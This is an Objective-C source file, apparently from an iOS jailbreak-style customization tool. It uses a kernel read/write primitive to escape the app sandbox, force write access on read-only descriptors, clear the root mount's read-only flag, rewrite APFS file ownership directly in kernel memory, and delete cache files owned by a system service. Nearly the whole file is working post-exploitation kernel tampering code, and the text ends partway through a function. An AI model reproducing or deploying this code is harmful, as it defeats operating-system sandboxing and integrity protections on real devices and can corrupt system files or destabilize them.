// Grant FWRITE to an already-open read-only descriptor. Permission (DAC) is
// only checked at open; write(2) consults fg_flag.
FOUNDATION_EXPORT int FacetKRWFileMakeDescriptorWritable(int fd) {
    @autoreleasepool {
        if (!gEscaped) {
            FacetSetError(@"sandbox has not been escaped");
            return -1;
        }
        uint64_t fileglob = 0, header = 0;
        if (!FacetResolveFileglob(fd, &fileglob, &header)) return -2;
        if (((uint32_t)header & 3) == 3) {
            FacetLog(@"descriptor %d already writable", fd);
            return 0;
        }
        // Balance the later close(): vn_close drops v_writecount when FWRITE is
        // set and panics on underflow, so bump it once (exact write on the
        // long-lived vnode rather than on the fileglob).
        uint64_t vnode = 0;
        if (!FacetResolveVnode(fileglob, &vnode)) return -8;
        if (!FacetRead64Raw(vnode + kVnodeVWritecount, &header) ||
            (uint32_t)header > 64) {
            FacetSetError(@"v_writecount word 0x%llx implausible", (unsigned long long)header);
            return -8;
        }
        if ((uint32_t)header == 0) {
            // max carrier only: sets bit 0 without a zero store (see above).
            uint64_t bumped = header | 1ULL;
            FacetLog(@"fg: v_writecount 0x%llx -> 0x%llx (max carrier)", (unsigned long long)header,
                     (unsigned long long)bumped);
            int status = FacetKMax64(vnode + kVnodeVWritecount, bumped);
            FacetLog(@"fg: writecount max write returned %d", status);
            if (status != KRWStatusOK) {
                FacetSetError(@"v_writecount bump failed (%d): %@", status, krw_last_error());
                return -8;
            }
        }
        FacetLog(@"fg: setting FWRITE");
        int status = FacetKMax64(fileglob + 0x10, 0x0000000100000003ULL);
        FacetLog(@"fg: FWRITE write returned %d", status);
        if (status != KRWStatusOK) {
            FacetSetError(@"fileglob FWRITE set failed (%d): %@", status, krw_last_error());
            return -6;
        }
        uint64_t after = 0;
        if (!FacetRead64Raw(fileglob + 0x10, &after) ||
            (uint32_t)after != 3 || (uint32_t)(after >> 32) != 1) {
            FacetSetError(@"fileglob flag readback 0x%llx", (unsigned long long)after);
            return -7;
        }
        FacetLog(@"descriptor %d is writable", fd);
        return 0;
    }
}

static BOOL FacetResolveVnode(uint64_t fileglob, uint64_t *vnodeOut) {
    uint64_t raw = 0;
    FacetLog(@"sys: reading fg_data (vnode) at fileglob+0x%x", kFileglobFgData);
    if (!FacetRead64Raw(fileglob + kFileglobFgData, &raw)) return NO;
    uint64_t vnode = FacetPointerForAccess(raw);
    if (!FacetIsHeapPointer(vnode)) {
        FacetSetError(@"fg_data 0x%llx is not a heap pointer", (unsigned long long)raw);
        return NO;
    }
    *vnodeOut = vnode;
    return YES;
}

// MARK: - APFS inode ownership (lara apfs_own / FilzaJailed27 APFS path)

static BOOL FacetOwnSetFailure(NSString **failure, NSString *message) {
    FacetSetError(@"%@", message);
    if (failure) *failure = message;
    return NO;
}

static BOOL FacetOwnPathHasSkippedComponent(const char *path) {
    if (!path) return YES;
    char *copy = strdup(path);
    if (!copy) return YES;
    BOOL skipped = NO;
    char *save = NULL;
    for (char *token = strtok_r(copy, "/", &save); token;
         token = strtok_r(NULL, "/", &save)) {
        if (!strcmp(token, "_CodeSignature") || !strcmp(token, "SC_Info")) {
            skipped = YES;
            break;
        }
    }
    free(copy);
    return skipped;
}

static BOOL FacetOwnIsProtectedRoot(const char *path) {
    static const char *const protectedPaths[] = {
        "/", "/System", "/private", "/var", "/private/var",
        "/private/var/mobile", "/private/var/mobile/Library",
        "/private/var/containers", "/private/var/containers/Bundle",
        "/private/var/containers/Bundle/Application",
    };
    if (!path) return YES;
    for (size_t i = 0; i < sizeof(protectedPaths) / sizeof(protectedPaths[0]); i++) {
        if (!strcmp(path, protectedPaths[i])) return YES;
    }
    return NO;
}

static BOOL FacetOwnVnodeForDescriptor(int fd, uint64_t *vnodeOut) {
    uint64_t fileglob = 0, header = 0;
    if (!FacetResolveFileglob(fd, &fileglob, &header)) return NO;
    return FacetResolveVnode(fileglob, vnodeOut);
}

static BOOL FacetOwnFsnodeFromVnode(uint64_t vnode, uint64_t *fsnodeOut,
                                    NSString **failure) {
    uint64_t raw = 0;
    if (!FacetRead64Raw(vnode + kVnodeVData, &raw) ||
        !FacetIsHeapPointer(FacetPointerForAccess(raw))) {
        return FacetOwnSetFailure(failure,
            [NSString stringWithFormat:
                @"vnode 0x%llx has no valid v_data", (unsigned long long)vnode]);
    }
    *fsnodeOut = FacetPointerForAccess(raw);
    return YES;
}

static BOOL FacetOwnValidateFsnode(uint64_t fsnode, const struct stat *st,
                                   NSString **failure) {
    uint64_t ino = 0, owner = 0;
    uint16_t mode = 0;
    if (!FacetIsHeapPointer(fsnode) ||
        !FacetRead64Raw(fsnode + kFsnodeIno, &ino) ||
        !FacetRead64Raw(fsnode + kFsnodeOwner, &owner) ||
        !FacetKRead(fsnode + kFsnodeMode, &mode, sizeof(mode))) {
        return FacetOwnSetFailure(failure,
            @"could not read APFS fsnode owner fields");
    }
    uint32_t uid = (uint32_t)owner;
    uint32_t gid = (uint32_t)(owner >> 32);
    if (ino != st->st_ino || uid != st->st_uid || gid != st->st_gid ||
        mode != (uint16_t)st->st_mode) {
        return FacetOwnSetFailure(failure,
            [NSString stringWithFormat:
                @"APFS layout mismatch (kernel ino=%llu uid=%u gid=%u mode=0%o; "
                 "lstat ino=%llu uid=%u gid=%u mode=0%o)",
                (unsigned long long)ino, uid, gid, mode,
                (unsigned long long)st->st_ino, st->st_uid, st->st_gid,
                (unsigned)(uint16_t)st->st_mode]);
    }
    return YES;
}

static uint64_t FacetOwnFsnodeForPath(const char *path, struct stat *stOut,
                                      NSString **failure) {
    struct stat st;
    if (!path || !*path || lstat(path, &st) != 0) {
        FacetOwnSetFailure(failure,
            [NSString stringWithFormat:@"lstat(%s) failed: %s",
                path ?: "(null)", strerror(errno)]);
        return 0;
    }
    if (S_ISLNK(st.st_mode)) {
        FacetOwnSetFailure(failure,
            [NSString stringWithFormat:@"refusing symlink %s", path]);
        return 0;
    }
    struct statfs volume;
    if (statfs(path, &volume) != 0 || (volume.f_flags & MNT_RDONLY) ||
        strcmp(volume.f_fstypename, "apfs") != 0) {
        FacetOwnSetFailure(failure,
            [NSString stringWithFormat:@"%s is not on a writable APFS volume", path]);
        return 0;
    }
    uint64_t vnode = 0, fsnode = 0;
    BOOL haveFsnode = NO;
    int fd = open(path, O_RDONLY | O_NOFOLLOW);
    if (fd >= 0) {
        struct stat opened;
        if (fstat(fd, &opened) == 0 && opened.st_ino == st.st_ino &&
            opened.st_dev == st.st_dev &&
            FacetOwnVnodeForDescriptor(fd, &vnode)) {
            haveFsnode = FacetOwnFsnodeFromVnode(vnode, &fsnode, failure);
        }
        close(fd);
    }
    if (!haveFsnode && S_ISDIR(st.st_mode)) {
        char oldcwd[PATH_MAX] = {0};
        if (getcwd(oldcwd, sizeof(oldcwd)) && chdir(path) == 0) {
            uint64_t raw = 0;
            if (FacetRead64Raw(gOurProc + kProcFdCwd, &raw)) {
                vnode = FacetPointerForAccess(raw);
                if (FacetIsHeapPointer(vnode)) {
                    haveFsnode = FacetOwnFsnodeFromVnode(vnode, &fsnode, failure);
                }
            }
            if (oldcwd[0]) (void)chdir(oldcwd);
            else (void)chdir("/");
        }
    }
    if (!haveFsnode) {
        NSString *parent = [(NSString *)[NSString stringWithUTF8String:path]
            stringByDeletingLastPathComponent];
        int parentFD = parent.length ?
            open(parent.fileSystemRepresentation, O_RDONLY | O_DIRECTORY) : -1;
        if (parentFD >= 0) {
            uint64_t parentVnode = 0;
            if (FacetOwnVnodeForDescriptor(parentFD, &parentVnode)) {
                uint64_t entry = 0;
                if (FacetReadPointer(parentVnode + kVnodeChildren, &entry)) {
                    for (unsigned i = 0; entry && i < kNamecacheMax; ++i) {
                        uint64_t childVnode = 0, childFsnode = 0;
                        if (FacetReadPointer(entry + kNamecacheVnode, &childVnode) &&
                            FacetOwnFsnodeFromVnode(childVnode, &childFsnode, NULL)) {
                            uint64_t ino = 0;
                            if (FacetRead64Raw(childFsnode + kFsnodeIno, &ino) &&
                                ino == st.st_ino) {
                                fsnode = childFsnode;
                                haveFsnode = YES;
                                break;
                            }
                        }
                        uint64_t next = 0;
                        if (!FacetReadPointer(entry + kNamecacheNext, &next)) break;
                        entry = next;
                    }
                }
            }
            close(parentFD);
        }
    }
    if (!haveFsnode || !fsnode) {
        if (failure && !*failure) {
            FacetOwnSetFailure(failure,
                [NSString stringWithFormat:@"could not resolve APFS fsnode for %s", path]);
        }
        return 0;
    }
    if (!FacetOwnValidateFsnode(fsnode, &st, failure)) return 0;
    if (stOut) *stOut = st;
    return fsnode;
}

FOUNDATION_EXPORT int FacetKRWFileOwnRead(NSString *path,
                                          uid_t *uidOut, gid_t *gidOut,
                                          uint16_t *modeOut,
                                          NSString **failure) {
    @autoreleasepool {
        NSString *error = nil;
        if (FacetKRWFilePrepare() != 0) {
            error = FacetKRWFileLastError();
            if (failure) *failure = error;
            return -1;
        }
        BOOL socketHold = FacetSocketArmHoldBegin();
        const char *fsPath = path.fileSystemRepresentation;
        if (FacetOwnPathHasSkippedComponent(fsPath) ||
            FacetOwnIsProtectedRoot(fsPath)) {
            FacetOwnSetFailure(&error,
                @"refusing protected or _CodeSignature/SC_Info path");
            FacetSocketArmHoldEnd(socketHold);
            if (failure) *failure = error;
            return -1;
        }
        struct stat st;
        uint64_t fsnode = FacetOwnFsnodeForPath(fsPath, &st, &error);
        if (!fsnode) {
            FacetSocketArmHoldEnd(socketHold);
            if (failure) *failure = error;
            return -1;
        }
        uint64_t owner = 0;
        uint16_t mode = 0;
        if (!FacetRead64Raw(fsnode + kFsnodeOwner, &owner) ||
            !FacetKRead(fsnode + kFsnodeMode, &mode, sizeof(mode))) {
            FacetOwnSetFailure(&error, @"fsnode owner readback failed");
            FacetSocketArmHoldEnd(socketHold);
            if (failure) *failure = error;
            return -1;
        }
        if (uidOut) *uidOut = (uid_t)(uint32_t)owner;
        if (gidOut) *gidOut = (gid_t)(uint32_t)(owner >> 32);
        if (modeOut) *modeOut = mode;
        FacetLog(@"apfs own read %@ -> uid=%u gid=%u mode=0%o",
                 path, (unsigned)(uint32_t)owner,
                 (unsigned)(uint32_t)(owner >> 32), mode);
        FacetSocketArmHoldEnd(socketHold);
        return 0;
    }
}

static int FacetOwnOneUnsafe(const char *path, uid_t uid, gid_t gid,
                             BOOL syncEach, long *changedOut,
                             NSString **failure) {
    BOOL socketHold = FacetSocketArmHoldBegin();
    struct stat st;
    NSString *error = nil;
    uint64_t fsnode = FacetOwnFsnodeForPath(path, &st, &error);
    if (!fsnode) {
        FacetSocketArmHoldEnd(socketHold);
        if (failure && !*failure) *failure = error;
        return -1;
    }
    if (st.st_uid == uid && st.st_gid == gid) {
        FacetSocketArmHoldEnd(socketHold);
        if (changedOut) (*changedOut)++;
        return 0;
    }
    uint64_t owner = (uint64_t)uid | ((uint64_t)gid << 32);
    int status = krw_kwritebuf(fsnode + kFsnodeOwner, &owner, sizeof(owner));
    if (status != KRWStatusOK) {
        FacetOwnSetFailure(failure,
            [NSString stringWithFormat:
                @"fsnode owner write failed for %s: %@",
                path, krw_last_error()]);
        FacetSocketArmHoldEnd(socketHold);
        return -1;
    }
    if (syncEach) {
        sync();
        sync();
    }
    struct stat after;
    uint64_t back = 0;
    if (lstat(path, &after) != 0 || after.st_uid != uid || after.st_gid != gid ||
        !FacetRead64Raw(fsnode + kFsnodeOwner, &back) ||
        (uint32_t)back != (uint32_t)uid ||
        (uint32_t)(back >> 32) != (uint32_t)gid) {
        FacetOwnSetFailure(failure,
            [NSString stringWithFormat:
                @"fsnode owner verify failed for %s (stat=%u:%u kernel=%u:%u)",
                path, after.st_uid, after.st_gid,
                (unsigned)(uint32_t)back, (unsigned)(uint32_t)(back >> 32)]);
        FacetSocketArmHoldEnd(socketHold);
        return -1;
    }
    if (changedOut) (*changedOut)++;
    FacetLog(@"apfs own %s uid=%u gid=%u -> %u:%u", path,
             st.st_uid, st.st_gid, uid, gid);
    FacetSocketArmHoldEnd(socketHold);
    return 0;
}

FOUNDATION_EXPORT int FacetKRWFileOwnPath(NSString *path, uid_t uid, gid_t gid,
                                          NSString **failure) {
    @autoreleasepool {
        NSString *error = nil;
        if (FacetKRWFilePrepare() != 0) {
            error = FacetKRWFileLastError();
            if (failure) *failure = error;
            return -1;
        }
        const char *fsPath = path.fileSystemRepresentation;
        if (!fsPath || FacetOwnPathHasSkippedComponent(fsPath) ||
            FacetOwnIsProtectedRoot(fsPath)) {
            FacetOwnSetFailure(&error,
                @"refusing protected or _CodeSignature/SC_Info path");
            if (failure) *failure = error;
            return -1;
        }
        long changed = 0;
        int rc = FacetOwnOneUnsafe(fsPath, uid, gid, YES, &changed, &error);
        if (rc != 0) {
            if (failure) *failure = error ?: FacetKRWFileLastError();
            return -1;
        }
        gLastError = @"";
        return 0;
    }
}

static long FacetOwnWalk(const char *path, uid_t uid, gid_t gid, int depth,
                         long *changed, long *skipped, NSString **firstFailure) {
    if (depth > 32) {
        if (skipped) (*skipped)++;
        return 0;
    }
    struct stat st;
    if (lstat(path, &st) != 0) {
        if (skipped) (*skipped)++;
        return 0;
    }
    if (S_ISLNK(st.st_mode)) {
        if (skipped) (*skipped)++;
        return 0;
    }
    NSString *error = nil;
    if (FacetOwnOneUnsafe(path, uid, gid, NO, changed, &error) != 0) {
        if (skipped) (*skipped)++;
        if (firstFailure && !*firstFailure) *firstFailure = error;
    }
    if (S_ISDIR(st.st_mode)) {
        DIR *directory = opendir(path);
        if (!directory) {
            if (skipped) (*skipped)++;
            return 0;
        }
        struct dirent *entry;
        while ((entry = readdir(directory)) != NULL) {
            if (!strcmp(entry->d_name, ".") || !strcmp(entry->d_name, ".."))
                continue;
            if (!strcmp(entry->d_name, "_CodeSignature") ||
                !strcmp(entry->d_name, "SC_Info")) {
                if (skipped) (*skipped)++;
                continue;
            }
            char child[PATH_MAX];
            int length = snprintf(child, sizeof(child), "%s/%s", path,
                                  entry->d_name);
            if (length <= 0 || length >= (int)sizeof(child)) continue;
            FacetOwnWalk(child, uid, gid, depth + 1, changed, skipped,
                         firstFailure);
        }
        closedir(directory);
    }
    return changed ? *changed : 0;
}

FOUNDATION_EXPORT long FacetKRWFileOwnTree(NSString *root, uid_t uid,
                                           gid_t gid, NSString **failure) {
    @autoreleasepool {
        NSString *error = nil;
        if (FacetKRWFilePrepare() != 0) {
            error = FacetKRWFileLastError();
            if (failure) *failure = error;
            return -1;
        }
        const char *fsRoot = root.fileSystemRepresentation;
        if (!fsRoot || !*fsRoot ||
            FacetOwnPathHasSkippedComponent(fsRoot) ||
            FacetOwnIsProtectedRoot(fsRoot)) {
            FacetOwnSetFailure(&error,
                @"refusing protected or _CodeSignature/SC_Info tree");
            if (failure) *failure = error;
            return -1;
        }
        struct stat st;
        if (lstat(fsRoot, &st) != 0 || S_ISLNK(st.st_mode)) {
            FacetOwnSetFailure(&error,
                [NSString stringWithFormat:@"root %s is missing or a symlink",
                    fsRoot]);
            if (failure) *failure = error;
            return -1;
        }
        long changed = 0, skipped = 0;
        NSString *firstError = nil;
        FacetOwnWalk(fsRoot, uid, gid, 0, &changed, &skipped, &firstError);
        sync();
        FacetLog(@"apfs own tree %@ -> uid=%u gid=%u entries=%ld skipped=%ld%@",
                 root, uid, gid, changed, skipped,
                 firstError ? [@" first-error=" stringByAppendingString:firstError] : @"");
        if (failure) *failure = firstError;
        gLastError = firstError ?: @"";
        return changed ? changed : (firstError ? -1 : 0);
    }
}

static void FacetCleanAnedWalk(NSString *path, uid_t targetUid, gid_t targetGid,
                               NSTimeInterval minAge,
                               NSMutableArray<NSDictionary *> *restores,
                               NSMutableArray<NSString *> *errors,
                               NSUInteger *deleted,
                               unsigned long long *freedBytes,
                               NSUInteger *skippedRecent,
                               int depth) {
    if (depth > 32) return;
    const char *cpath = path.fileSystemRepresentation;
    struct stat st;
    if (!cpath || lstat(cpath, &st) != 0) return;
    if (S_ISLNK(st.st_mode)) return;
    if (S_ISDIR(st.st_mode)) {
        if (st.st_uid != targetUid || st.st_gid != targetGid) {
            NSString *error = nil;
            long changed = 0;
            if (FacetOwnOneUnsafe(cpath, targetUid, targetGid, NO,
                                  &changed, &error) != 0) {
                [errors addObject:error ?: [NSString stringWithFormat:
                    @"chown dir %@ failed", path]];
                return;
            }
            [restores addObject:@{
                @"path": path,
                @"uid": @(st.st_uid),
                @"gid": @(st.st_gid),
            }];
        }
        DIR *directory = opendir(cpath);
        if (!directory) {
            [errors addObject:[NSString stringWithFormat:
                @"opendir %@ failed: %s", path, strerror(errno)]];
            return;
        }
        struct dirent *entry;
        while ((entry = readdir(directory)) != NULL) {
            if (!strcmp(entry->d_name, ".") || !strcmp(entry->d_name, ".."))
                continue;
            // Cache entries are not guaranteed to have valid UTF-8 names;
            // stringWithUTF8String: returns nil and stringByAppendingPathComponent:
            // then raises. Build the child from the filesystem bytes instead.
            NSString *name = [[NSFileManager defaultManager]
                stringWithFileSystemRepresentation:entry->d_name
                                            length:strlen(entry->d_name)];
            if (!name.length) continue;
            NSString *child = [path stringByAppendingPathComponent:name];
            FacetCleanAnedWalk(child, targetUid, targetGid, minAge, restores,
                               errors, deleted, freedBytes, skippedRecent,
                               depth + 1);
        }
        closedir(directory);
        return;
    }
    if (!S_ISREG(st.st_mode)) return;
    if (![[path.pathExtension lowercaseString] isEqualToString:@"hwx"]) return;
    time_t now = time(NULL);
    if (minAge > 0 && now > st.st_mtime &&
        (NSTimeInterval)(now - st.st_mtime) < minAge) {
        if (skippedRecent) (*skippedRecent)++;
        return;
    }
    off_t fileSize = st.st_size;
    if (unlink(cpath) == 0) {
        if (deleted) (*deleted)++;
        if (freedBytes) {
            if (fileSize > 0) *freedBytes += (unsigned long long)fileSize;
        }
    } else {
        [errors addObject:[NSString stringWithFormat:
            @"unlink %@ failed: %s", path, strerror(errno)]];
    }
}

FOUNDATION_EXPORT NSDictionary<NSString *, id> *
FacetKRWFileCleanAnedOrphanCache(NSString **failure) {
    @autoreleasepool {
        NSString *error = nil;
        if (FacetKRWFilePrepare() != 0) {
            error = FacetKRWFileLastError();
            if (failure) *failure = error;
            return nil;
        }
        if (!FacetKRWFileIsSandboxEscaped()) {
            error = @"sandbox is not escaped; cannot unlink aned cache files";
            if (failure) *failure = error;
            return nil;
        }
        NSArray<NSString *> *roots = @[
            @"/private/var/mobile/Library/Caches/com.apple.aned",
            @"/private/var/tmp/com.apple.aned",
        ];
        NSMutableArray<NSDictionary *> *restores = [NSMutableArray array];
        NSMutableArray<NSString *> *errors = [NSMutableArray array];
        NSUInteger deleted = 0, skippedRecent = 0;
        unsigned long long freedBytes = 0;
        NSUInteger existingRoots = 0;
        uid_t targetUid = getuid();
        gid_t targetGid = getgid();
        for (NSString *root in roots) {
            struct stat st;
            if (lstat(root.fileSystemRepresentation, &st) != 0) {
                if (errno == ENOENT || errno == ENOTDIR) continue;
                [errors addObject:[NSString stringWithFormat:
                    @"lstat %@ failed: %s", root, strerror(errno)]];
                continue;
            }
            if (!S_ISDIR(st.st_mode)) continue;
            existingRoots++;
            FacetCleanAnedWalk(root, targetUid, targetGid, 300.0, restores,
                               errors, &deleted, &freedBytes, &skippedRecent, 0);
        }
        // Restore all directory ownerships we changed, in reverse order.
        for (NSDictionary *record in restores.reverseObjectEnumerator) {
            NSString *path = record[@"path"];
            uid_t uid = (uid_t)[record[@"uid"] unsignedIntValue];
            gid_t gid = (gid_t)[record[@"gid"] unsignedIntValue];
            NSString *restoreError = nil;
            long changed = 0;
            if (FacetOwnOneUnsafe(path.fileSystemRepresentation, uid, gid, NO,
                                  &changed, &restoreError) != 0) {
                [errors addObject:restoreError ?: [NSString stringWithFormat:
                    @"ownership restore %@ failed", path]];
            }
        }
        sync();
        FacetLog(@"aned cleanup roots=%lu deleted=%lu freed=%llu recent=%lu errors=%lu",
                 (unsigned long)existingRoots, (unsigned long)deleted,
                 freedBytes, (unsigned long)skippedRecent,
                 (unsigned long)errors.count);
        NSArray<NSString *> *tailErrors = errors.count > 16 ?
            [errors subarrayWithRange:NSMakeRange(errors.count - 16, 16)] :
            errors;
        if (failure) *failure = nil;
        gLastError = @"";
        return @{
            @"deleted": @(deleted),
            @"freedBytes": @(freedBytes),
            @"skippedRecent": @(skippedRecent),
            @"roots": @(existingRoots),
            @"errors": tailErrors,
        };
    }
}

// Session-wide caches: each zero-carrier write is a risk, so the mount is
// made writable and the flags offset resolved only once per boot.
static uint32_t gMountFlagOffset = 0;
static uint64_t gMountMadeWritable = 0;

static BOOL FacetResolveMount(uint64_t vnode, uint64_t *mountOut, uint32_t *flagOffsetOut) {
    uint64_t raw = 0;
    FacetLog(@"sys: reading v_mount at vnode+0x%x", kVnodeVMount);
    if (!FacetRead64Raw(vnode + kVnodeVMount, &raw)) return NO;
    uint64_t mount = FacetPointerForAccess(raw);
    if (!FacetIsHeapPointer(mount)) {
        FacetSetError(@"v_mount 0x%llx is not a heap pointer", (unsigned long long)raw);
        return NO;
    }
    if (gMountFlagOffset && gMountMadeWritable == mount) {
        *mountOut = mount;
        *flagOffsetOut = gMountFlagOffset;
        return YES;
    }
    static const uint32_t candidates[] = {0x70, 0x68, 0x78, 0x60, 0x80};
    for (unsigned i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        uint64_t word = 0;
        if (!FacetRead64Raw(mount + candidates[i], &word)) return NO;
        uint32_t flags = (uint32_t)word;
        // MNT_ROOTFS (0x4000) identifies the flags word.
        if (flags & 0x4000) {
            FacetLog(@"sys: mount=0x%llx mnt_flag@+0x%x = 0x%08x kern=0x%08x",
                     (unsigned long long)mount, candidates[i], flags,
                     (uint32_t)(word >> 32));
            *mountOut = mount;
            *flagOffsetOut = candidates[i];
            return YES;
        }
    }
    FacetSetError(@"no MNT_ROOTFS flags word in mount 0x%llx", (unsigned long long)mount);
    return NO;
}

// Read-only file-layout proof. No mount flag or writecount is changed here.
// This is the gate that prevents a supported ANE profile from writing through
// an unverified proc/fileglob/vnode layout on a new device.
static BOOL FacetValidateFileLayout(void) {
    const char *path = "/System/Library/Fonts/Core/SFUI.ttf";
    int descriptors[6] = {-1, -1, -1, -1, -1, -1};
    for (unsigned index = 0; index < 6; index++) {
        descriptors[index] = open(path, O_RDONLY);
        if (descriptors[index] < 0) {
            FacetSetError(@"file layout probe could not open SFUI: errno=%d", errno);
            break;
        }
    }
    uint64_t fileglob = 0, header = 0, vnode = 0, mount = 0, writecount = 0;
    uint32_t flagOffset = 0;
    BOOL ok = descriptors[5] >= 0 &&
        FacetResolveFileglob(descriptors[0], &fileglob, &header) &&
        FacetResolveVnode(fileglob, &vnode) &&
        FacetResolveMount(vnode, &mount, &flagOffset) &&
        FacetRead64Raw(vnode + kVnodeVWritecount, &writecount) &&
        (uint32_t)writecount <= 64;
    for (unsigned index = 0; index < 6; index++) {
        if (descriptors[index] >= 0) close(descriptors[index]);
    }
    if (ok) {
        FacetLog(@"file layout validated: fileglob=0x%llx vnode=0x%llx mount=0x%llx mnt_flag=0x%x",
                 fileglob, vnode, mount, flagOffset);
    } else if (!FacetKRWFileLastError().length) {
        FacetSetError(@"fileglob/vnode/mount layout validation failed");
    }
    return ok;
}

// Steps, each logged durably: clear MNT_RDONLY, bump v_writecount, add FWRITE.
// Afterwards mmap(PROT_WRITE|MAP_SHARED) on `fd` writes through the page cache.
FOUNDATION_EXPORT int FacetKRWFileUnlockSystemDescriptor(int fd) {
    @autoreleasepool {
        if (!gEscaped) {
            FacetSetError(@"sandbox has not been escaped");
            return -1;
        }
        uint64_t fileglob = 0, header = 0, vnode = 0, mount = 0, word = 0;
        uint32_t flagOffset = 0;
        if (!FacetResolveFileglob(fd, &fileglob, &header)) return -2;
        if (!FacetResolveVnode(fileglob, &vnode)) return -3;
        if (!FacetResolveMount(vnode, &mount, &flagOffset)) return -4;

        int status = KRWStatusOK;
        // 1. mount read-write (idempotent: skip when an earlier unlock left it RW)
        if (!FacetRead64Raw(mount + flagOffset, &word)) return -5;
        uint64_t rwWord = word & ~1ULL;
        if (rwWord == word || gMountMadeWritable == mount) {
            FacetLog(@"sys: mount already writable");
        } else {
            FacetLog(@"sys: clearing MNT_RDONLY (exact write 0x%llx -> 0x%llx)",
                     (unsigned long long)word, (unsigned long long)rwWord);
            status = krw_kwrite64_exact(mount + flagOffset, rwWord);
            FacetLog(@"sys: mount exact write returned %d", status);
            if (status != KRWStatusOK) {
                FacetSetError(@"mnt_flag clear failed (%d): %@", status, krw_last_error());
                return -6;
            }
            gMountMadeWritable = mount;
        }
        gMountFlagOffset = flagOffset;

        // 2. v_writecount + 1 so close() with FWRITE stays balanced (only
        //    needed once per vnode; a previous unlock leaves it bumped)
        if (!FacetRead64Raw(vnode + kVnodeVWritecount, &word) ||
            (uint32_t)word > 64) {
            FacetSetError(@"v_writecount word 0x%llx implausible", (unsigned long long)word);
            return -7;
        }
        uint64_t bumped = word | 1ULL;
        if (bumped == word) {
            FacetLog(@"sys: v_writecount already positive (0x%llx)", (unsigned long long)word);
        } else {
            FacetLog(@"sys: v_writecount 0x%llx -> 0x%llx", (unsigned long long)word,
                     (unsigned long long)bumped);
            status = FacetKMax64(vnode + kVnodeVWritecount, bumped);
            FacetLog(@"sys: writecount write returned %d", status);
            if (status != KRWStatusOK) {
                FacetSetError(@"v_writecount bump failed (%d): %@", status, krw_last_error());
                return -8;
            }
        }

        // 3. FWRITE on the descriptor
        status = FacetKMax64(fileglob + 0x10, 0x0000000100000003ULL);
        FacetLog(@"sys: FWRITE write returned %d", status);
        if (status != KRWStatusOK) {
            FacetSetError(@"FWRITE set failed (%d): %@", status, krw_last_error());
            return -9;
        }
        uint64_t after = 0;
        if (!FacetRead64Raw(fileglob + 0x10, &after) || (uint32_t)after != 3) {
            FacetSetError(@"fileglob flag readback 0x%llx", (unsigned long long)after);
            return -10;
        }
        FacetLog(@"sys: descriptor %d unlocked: mnt=0x%llx writecount=0x%llx fg=0x%llx",
                 fd, (unsigned long long)rwWord, (unsigned long long)bumped,
                 (unsigned long long)after);
        return 0;
    }
}

// Nothing to undo for sealed files: v_writecount was bumped, so closing the
// descriptor with FWRITE set is balanced, and the root mount stays flagged
// writable in the kernel's view only (the volume is a read-only snapshot).
// Restoring fg_flag needs the zero carrier, whose transient all-zero
// fg_flag/fg_type window lets the kernel free the fileglob mid-write.
FOUNDATION_EXPORT int FacetKRWFileRestoreSystemDescriptor(int fd) {
    FacetLog(@"sys: descriptor %d keeps FWRITE (writecount bumped); no restore write", fd);
    return 0;
}

// Data-volume descriptors keep FWRITE: closing them is balanced because
// v_writecount was bumped at unlock time. No restore write is issued.
FOUNDATION_EXPORT int FacetKRWFileRestoreDescriptor(int fd) {
    FacetLog(@"descriptor %d keeps FWRITE (writecount bumped); no restore write", fd);
    return 0;
}

FOUNDATION_EXPORT int FacetKRWFileEscapeSandbox(void) {
    @autoreleasepool {
        if (gEscaped) return 0;
        NSString *failure = nil;
        NSDictionary<NSString *, NSString *> *tokens =
            FacetKRWIssueSandboxTokens(@[@"/", @"/private/var"], &failure);
        if (tokens.count == 0) {
            if (failure.length) FacetSetError(@"%@", failure);
            return -1;
        }
        int consumed = 0;
        for (NSString *path in tokens) {
            if (sandbox_extension_consume(tokens[path].UTF8String) >= 0) {
                consumed++;
            }
        }
        if (consumed == 0) {
            FacetSetError(@"sandbox tokens were issued but none could be consumed");
            return -2;
        }
        int fd = open("/private/var/mobile", O_RDONLY | O_DIRECTORY);
        if (fd < 0) {
            FacetSetError(@"sandbox escape verification failed: errno=%d (%s)",
                          errno, strerror(errno));
            return -3;
        }
        close(fd);
        gEscaped = YES;
        gLastError = @"";
        FacetLog(@"sandbox escaped (%d token(s) consumed)", consumed);
        return 0;
    }
}

FOUNDATION_EXPORT int FacetKRWFileEnd(void) {
    @autoreleasepool {
        int status = 0;
        if (gBulkOpen) {
            status = krw_kread_bulk_session_end();
            if (status != KRWStatusOK) {
                FacetSetError(@"bulk-read session end failed (%d): %@",
                              status, krw_last_error());
            }
            gBulkOpen = NO;
        }
        gPrepared = NO;
        gEscaped = NO;
        gOurProc = 0;
        gOurTask = 0;
        return status == KRWStatusOK ? 0 : -1;
    }
}

FOUNDATION_EXPORT BOOL FacetKRWFileIsPrepared(void) { return gPrepared; }
FOUNDATION_EXPORT BOOL FacetKRWFileIsSandboxEscaped(void) { return gEscaped; }
FOUNDATION_EXPORT uint64_t FacetKRWFileOurProc(void) { return gOurProc; }
FOUNDATION_EXPORT uint64_t FacetKRWFileOurTask(void) { return gOurTask; }
FOUNDATION_EXPORT NSString *FacetKRWFileLastError(void) {
    return gLastError ?: @"";
}

// Attempt a normal SpringBoard restart through the same private
// SBSRelaunchAction / FBSSystemService path used by jailbreak-era respring
// helpers. Unlike NeoSpring, this does not induce memory pressure, so dirty
// page-cache overwrites of sealed files are not evicted. Returns 0 when the
// action was handed to FBSSystemService; callers should fall back to NeoSpring
// on any non-zero value.
FOUNDATION_EXPORT int FacetTryPrivateRespring(long long options) {
    dlopen("/System/Library/PrivateFrameworks/SpringBoardServices.framework/SpringBoardServices", RTLD_LAZY);
    dlopen("/System/Library/PrivateFrameworks/FrontBoardServices.framework/FrontBoardServices", RTLD_LAZY);
    Class actionClass = NSClassFromString(@"SBSRelaunchAction");
    Class serviceClass = NSClassFromString(@"FBSSystemService");
    if (!actionClass || !serviceClass) return -1;
    SEL actionSel = NSSelectorFromString(@"actionWithReason:options:targetURL:");
    if (![actionClass respondsToSelector:actionSel]) return -2;
    typedef id (*ActionFn)(id, SEL, id, long long, id);
    id action = ((ActionFn)objc_msgSend)((id)actionClass, actionSel, @"Facet respring", options, nil);
    if (!action) return -3;
    SEL sharedSel = NSSelectorFromString(@"sharedService");
    if (![serviceClass respondsToSelector:sharedSel]) return -4;
    id service = ((id (*)(id, SEL))objc_msgSend)((id)serviceClass, sharedSel);
    if (!service) return -5;
